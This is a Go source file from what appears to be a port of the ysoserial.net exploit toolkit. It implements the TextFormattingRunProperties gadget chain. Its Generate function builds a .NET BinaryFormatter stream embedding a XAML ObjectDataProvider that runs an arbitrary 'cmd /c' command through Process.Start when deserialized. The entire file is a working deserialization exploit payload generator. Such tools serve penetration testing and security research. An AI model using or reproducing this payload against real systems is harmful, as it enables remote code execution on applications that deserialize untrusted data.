package gadgetchains

import (
	"fmt"
	"github.com/esonhugh/ysoysoserial.net/dotnet/enums"
	"github.com/esonhugh/ysoysoserial.net/dotnet/types"
)

type TextFormattingRunProperties struct {
	*types.SerializedStream
}

func (g *TextFormattingRunProperties) GetStream() *types.SerializedStream {
	return g.SerializedStream
}

func (g *TextFormattingRunProperties) Generate(cmd string) (ISerializedStream, error) {
	resourceDictionary := fmt.Sprintf(`<ResourceDictionary xmlns="http://schemas.microsoft.com/winfx/2006/xaml/presentation" xmlns:X="http://schemas.microsoft.com/winfx/2006/xaml" xmlns:S="clr-namespace:System;assembly=mscorlib" xmlns:D="clr-namespace:System.Diagnostics;assembly=system"><ObjectDataProvider X:Key="" ObjectType="{X:Type D:Process}" MethodName="Start"><ObjectDataProvider.MethodParameters><S:String>cmd</S:String><S:String>/c %s</S:String></ObjectDataProvider.MethodParameters></ObjectDataProvider></ResourceDictionary>`, cmd)

	stream := types.NewSerializedStream()

	library := &types.BinaryLibrary{
		LibraryId:   2,
		LibraryName: "Microsoft.PowerShell.Editor, Version=3.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35",
	}
	stream.AddRecord(&types.SerializationHeaderRecord{RootId: 1, HeaderId: -1, MajorVersion: 1, MinorVersion: 0})
	stream.AddRecord(library)

	classWithMembersAndTypes := &types.ClassWithMembersAndTypes{
		ClassInfo: &types.ClassInfo{
			ObjId:       1,
			Name:        "Microsoft.VisualStudio.Text.Formatting.TextFormattingRunProperties",
			MemberNames: []string{"ForegroundBrush"},
		},
		MemberTypeInfo: &types.MemberTypeInfo{
			BinaryTypeEnums: []enums.BinaryTypeEnum{enums.BinaryType_String},
		},
		LibraryId: library.LibraryId,
		MemberValues: []interface{}{
			&types.BinaryObjectString{ObjId: 3, String: resourceDictionary},
		},
	}
	stream.AddRecord(classWithMembersAndTypes)
	stream.AddRecord(&types.MessageEnd{})

	stream.SetObject(library.LibraryId, library)
	stream.SetObject(classWithMembersAndTypes.ClassInfo.ObjId, classWithMembersAndTypes)

	return &TextFormattingRunProperties{stream}, nil
}
